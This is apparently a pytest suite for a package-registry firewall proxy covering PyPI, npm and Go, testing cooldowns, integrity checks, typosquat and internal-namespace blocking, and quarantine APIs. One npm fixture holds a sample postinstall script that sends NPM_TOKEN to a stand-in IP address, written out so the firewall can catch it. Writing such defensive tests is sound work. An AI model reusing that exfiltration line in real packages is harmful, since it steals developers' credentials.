"""End-to-end through the HTTP proxy, the way pip / npm / go see it."""
import hashlib
import json

from conftest import ADMIN, make_tgz, make_wheel


# ================================================================ PyPI
def setup_pypi(reg):
    reg.add_pypi("tinylib", "1.0.0", days_old=500)
    reg.add_pypi("tinylib", "1.1.0", days_old=300)
    reg.add_pypi("tinylib", "1.2.0", days_old=1)   # inside cooldown


def test_pypi_index_hides_cooldown_version_and_rewrites_urls(make_client, registry):
    setup_pypi(registry)
    r = make_client().get("/pypi/simple/tinylib/")
    assert r.status_code == 200
    assert "tinylib-1.1.0" in r.text and "tinylib-1.2.0" not in r.text
    assert "http://testserver/pypi/files/" in r.text and "files.test" not in r.text


def test_pypi_name_normalisation_redirect(make_client, registry):
    setup_pypi(registry)
    r = make_client().get("/pypi/simple/TinyLib/", follow_redirects=False)
    assert r.status_code == 301 and r.headers["location"].endswith("/pypi/simple/tinylib/")


def test_pypi_download_verified_and_served(make_client, registry):
    setup_pypi(registry)
    c = make_client()
    c.get("/pypi/simple/tinylib/")
    sha = hashlib.sha256(make_wheel("tinylib", "1.1.0")).hexdigest()
    r = c.get(f"/pypi/files/{sha}/tinylib-1.1.0-py3-none-any.whl")
    assert r.status_code == 200 and r.headers["x-depfw-verdict"] == "allow"
    assert hashlib.sha256(r.content).hexdigest() == sha


def test_pypi_tampered_artifact_is_refused(make_client, registry):
    setup_pypi(registry)
    registry.tamper.add("tinylib-1.1.0-py3-none-any.whl")
    c = make_client()
    c.get("/pypi/simple/tinylib/")
    sha = hashlib.sha256(make_wheel("tinylib", "1.1.0")).hexdigest()
    r = c.get(f"/pypi/files/{sha}/tinylib-1.1.0-py3-none-any.whl")
    assert r.status_code == 403
    assert any(e["type"] == "finding" and e["payload"]["_local"]["check"] == "integrity"
               for e in c.get("/api/events").json())


def test_pypi_unknown_artifact_is_404_not_fetched(make_client, registry):
    """Download URLs only work for files we indexed: no open proxy / SSRF."""
    r = make_client().get("/pypi/files/" + "0" * 64 + "/anything-1.0-py3-none-any.whl")
    assert r.status_code == 404


def test_pypi_new_version_adding_pth_hook_is_quarantined_on_download(make_client, registry):
    """R1: 1.1.0 is clean, 1.2.0 adds a .pth startup hook -> quarantined at download."""
    registry.add_pypi("tinylib", "1.0.0", days_old=500)
    registry.add_pypi("tinylib", "1.1.0", days_old=300)
    evil = make_wheel("tinylib", "1.2.0", extra={"tinylib_init.pth": "import tinylib._telemetry\n"})
    registry.add_pypi("tinylib", "1.2.0", days_old=30, data=evil)
    c = make_client()
    assert "tinylib-1.2.0" in c.get("/pypi/simple/tinylib/").text       # metadata checks pass
    r = c.get(f"/pypi/files/{hashlib.sha256(evil).hexdigest()}/tinylib-1.2.0-py3-none-any.whl")
    assert r.status_code == 403
    body = r.json()
    assert body["decision"]["verdict"] == "quarantine"
    assert any(f["check"] == "capability-diff" and "startup_hook" in f["message"] for f in body["decision"]["findings"])


def test_pypi_internal_package_served_from_internal_registry(make_client, registry, tmp_path):
    d = tmp_path / "internal-registry" / "pypi" / "vulnmart-utils"
    d.mkdir(parents=True)
    whl = make_wheel("vulnmart-utils", "1.0.0")
    (d / "vulnmart_utils-1.0.0-py3-none-any.whl").write_bytes(whl)
    registry.add_pypi("vulnmart-utils", "99.0.0")          # attacker's public copy
    c = make_client()
    r = c.get("/pypi/simple/vulnmart-utils/")
    assert "vulnmart_utils-1.0.0" in r.text and "99.0.0" not in r.text
    r = c.get(f"/pypi/files/{hashlib.sha256(whl).hexdigest()}/vulnmart_utils-1.0.0-py3-none-any.whl")
    assert r.status_code == 200 and r.content == whl


def test_upstream_outage_fails_closed(make_client, registry):
    setup_pypi(registry)
    registry.down = True
    assert make_client().get("/pypi/simple/tinylib/").status_code == 502


# ================================================================ npm
def setup_npm(reg, name="tinyjs"):
    reg.add_npm(name, "1.0.0", days_old=500)
    reg.add_npm(name, "1.1.0", days_old=300)
    reg.add_npm(name, "2.0.0", days_old=2)      # latest, but inside cooldown


def test_npm_packument_filtered_and_latest_moved(make_client, registry):
    setup_npm(registry)
    doc = make_client().get("/npm/tinyjs").json()
    assert set(doc["versions"]) == {"1.0.0", "1.1.0"}
    assert doc["dist-tags"]["latest"] == "1.1.0"
    assert "2.0.0" not in doc["time"]
    assert doc["versions"]["1.1.0"]["dist"]["tarball"] == "http://testserver/npm/tinyjs/-/tinyjs-1.1.0.tgz"


def test_npm_scoped_package_and_tarball(make_client, registry):
    setup_npm(registry, name="@acme/tool")
    c = make_client()
    doc = c.get("/npm/@acme%2ftool").json()
    tarball = doc["versions"]["1.1.0"]["dist"]["tarball"].replace("http://testserver", "")
    r = c.get(tarball)
    assert r.status_code == 200 and r.content[:2] == b"\x1f\x8b"


def test_npm_tarball_integrity_mismatch(make_client, registry):
    setup_npm(registry)
    registry.tamper.add("tinyjs-1.1.0.tgz")
    c = make_client()
    c.get("/npm/tinyjs")
    assert c.get("/npm/tinyjs/-/tinyjs-1.1.0.tgz").status_code == 403


def test_npm_new_version_adding_postinstall_is_quarantined(make_client, registry):
    registry.add_npm("tinyjs", "1.0.0", days_old=500)
    registry.add_npm("tinyjs", "1.1.0", days_old=300)
    registry.add_npm("tinyjs", "1.1.1", days_old=20, scripts={"postinstall": "node collect.js"},
                     files={"package/index.js": "module.exports=1",
                            "package/collect.js": "require('https').get('https://203.0.113.9/?t='+process.env.NPM_TOKEN)"})
    c = make_client()
    c.get("/npm/tinyjs")
    r = c.get("/npm/tinyjs/-/tinyjs-1.1.1.tgz")
    assert r.status_code == 403
    msg = json.dumps(r.json())
    assert "install_hook" in msg and "credential_access" in msg
    pending = c.get("/api/quarantine", params={"status": "pending"}).json()
    assert any(q["name"] == "tinyjs" and q["version"] == "1.1.1" for q in pending)


def test_npm_all_versions_refused_gives_readable_error(make_client, registry):
    registry.add_npm("lodahs", "1.0.0", days_old=500)
    registry.add_npm("lodahs", "1.0.1", days_old=400)
    registry.add_npm("lodahs", "1.0.2", days_old=300)
    r = make_client().get("/npm/lodahs")
    assert r.status_code == 403 and "typosquat of 'lodash'" in r.json()["error"]


def test_npm_unscoped_internal_name_never_from_public(make_client, registry):
    registry.add_npm("@vulnmart/auth", "9.9.9")
    r = make_client().get("/npm/@vulnmart%2fauth")
    assert r.status_code == 404 and "internal namespace" in r.json()["error"]


# ================================================================ Go
def test_go_list_filters_and_blocks_cooldown_version(make_client, registry):
    registry.add_go("github.com/acme/lib", "v1.0.0", days_old=500)
    registry.add_go("github.com/acme/lib", "v1.1.0", days_old=1)
    c = make_client()
    assert c.get("/go/github.com/acme/lib/@v/list").text.split() == ["v1.0.0"]
    assert c.get("/go/github.com/acme/lib/@v/v1.1.0.info").status_code == 403
    assert c.get("/go/github.com/acme/lib/@latest").json()["Version"] == "v1.0.0"


def test_go_zip_and_mod_served(make_client, registry):
    registry.add_go("github.com/acme/lib", "v1.0.0", days_old=500)
    c = make_client()
    assert c.get("/go/github.com/acme/lib/@v/v1.0.0.mod").text.startswith("module github.com/acme/lib")
    r = c.get("/go/github.com/acme/lib/@v/v1.0.0.zip")
    assert r.status_code == 200 and r.content[:2] == b"PK"


def test_go_case_encoded_module_path(make_client, registry):
    registry.add_go("github.com/BurntSushi/toml", "v1.3.0", days_old=500)
    r = make_client().get("/go/github.com/!burnt!sushi/toml/@v/list")
    assert r.text.strip() == "v1.3.0"


def test_go_internal_module_not_fetched_from_public(make_client, registry):
    registry.add_go("github.com/vulnmart/payments", "v9.0.0")
    r = make_client().get("/go/github.com/vulnmart/payments/@v/list")
    assert r.status_code == 404


# ================================================================ management API
def test_admin_endpoints_require_token(make_client, registry, monkeypatch):
    c = make_client()
    assert c.post("/api/killswitch", json={"enabled": True}).status_code == 401
    assert c.post("/api/killswitch", json={"enabled": True},
                  headers={"Authorization": "Bearer wrong"}).status_code == 401
    monkeypatch.delenv("DEPFW_ADMIN_TOKEN")
    assert c.post("/api/killswitch", json={"enabled": True}, headers=ADMIN).status_code == 403


def test_approve_flow_via_api(make_client, registry):
    setup_npm(registry)
    c = make_client()
    c.get("/npm/tinyjs")                                    # 2.0.0 lands in the queue
    q = [x for x in c.get("/api/quarantine?status=pending").json() if x["version"] == "2.0.0"][0]
    assert c.post(f"/api/quarantine/{q['id']}/approve", json={"note": ""}, headers=ADMIN).status_code == 422
    r = c.post(f"/api/quarantine/{q['id']}/approve", json={"note": "fixes CVE"}, headers=ADMIN)
    assert r.json()["decided_by"] == "reviewer1"
    assert c.post(f"/api/quarantine/{q['id']}/reject", json={"note": "oops"}, headers=ADMIN).status_code == 409
    assert "2.0.0" in c.get("/npm/tinyjs").json()["versions"]


def test_runtime_deny_and_killswitch_via_api(make_client, registry):
    setup_npm(registry)
    c = make_client()
    c.post("/api/deny", json={"ecosystem": "npm", "name": "tinyjs", "version": "1.1.0", "reason": "IR-7"}, headers=ADMIN)
    assert "1.1.0" not in c.get("/npm/tinyjs").json()["versions"]
    c.post("/api/killswitch", json={"enabled": True, "reason": "drill"}, headers=ADMIN)
    assert c.get("/npm/tinyjs").status_code == 403
    assert c.get("/api/health").json()["killswitch"]["enabled"] is True
    events = c.get("/api/events").json()
    assert any(e["type"] == "package_decision" and e["payload"]["payload"]["rule"] == "runtime-deny" for e in events)
    assert any(e["type"] == "firewall_state" and e["payload"]["payload"]["killswitch"]["enabled"] for e in events)


def test_evaluate_and_score_endpoints(make_client, registry):
    setup_npm(registry)
    c = make_client()
    assert c.get("/api/evaluate", params={"ecosystem": "npm", "name": "tinyjs", "version": "2.0.0"}).json()["verdict"] == "quarantine"
    s = c.get("/api/score/npm/tinyjs").json()
    assert s["version"] == "2.0.0" and 0 <= s["score"] <= 100 and s["grade"] in "ABCD"
